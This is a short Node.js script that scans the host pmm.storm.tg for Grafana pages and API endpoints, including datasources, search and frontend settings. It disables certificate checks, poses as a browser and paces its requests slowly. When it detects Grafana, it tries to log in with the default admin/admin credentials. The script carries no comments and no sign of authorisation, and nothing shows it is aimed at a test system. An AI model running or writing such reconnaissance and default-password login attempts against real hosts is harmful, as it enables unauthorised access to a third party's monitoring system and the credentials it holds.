const https=require('https');
const H='pmm.storm.tg';
function get(path){return new Promise(res=>{const req=https.request({host:H,path:path,method:'GET',rejectUnauthorized:false,headers:{'user-agent':'Mozilla/5.0','accept':'*/*'},timeout:15000},r=>{let b='';r.on('data',d=>b+=d);r.on('end',()=>res({p:path,st:r.statusCode,h:r.headers,b:b.slice(0,400)}));});req.on('error',e=>res({p:path,err:String(e).slice(0,140)}));req.on('timeout',()=>{req.destroy();res({p:path,err:'timeout'});});req.end();});}
function post(path,body){return new Promise(res=>{const req=https.request({host:H,path:path,method:'POST',rejectUnauthorized:false,headers:{'user-agent':'Mozilla/5.0','content-type':'application/x-www-form-urlencoded','content-length':Buffer.byteLength(body)},timeout:15000},r=>{let b='';r.on('data',d=>b+=d);r.on('end',()=>res({p:path,st:r.statusCode,h:r.headers,b:b.slice(0,300)}));});req.on('error',e=>res({p:path,err:String(e).slice(0,140)}));req.on('timeout',()=>{req.destroy();res({p:path,err:'timeout'});});req.write(body);req.end();});}
const sleep=ms=>new Promise(r=>setTimeout(r,ms));
(async()=>{
 const paths=['/','/api/health','/public','/login','/graph/login','/graph/login/generic_oauth','/api/frontend/settings','/api/datasources','/api/search?query=x','/robots.txt'];
 let grafana=false;
 for(const p of paths){const r=await get(p);console.log('PROBE',JSON.stringify(r)); if(r.b&&/grafana|Grafana/i.test(r.b))grafana=true; await sleep(3000);}
 if(grafana){const r=await post('/login','username=admin&password=admin');console.log('PROBE_DEFAULT',JSON.stringify(r));}
})();
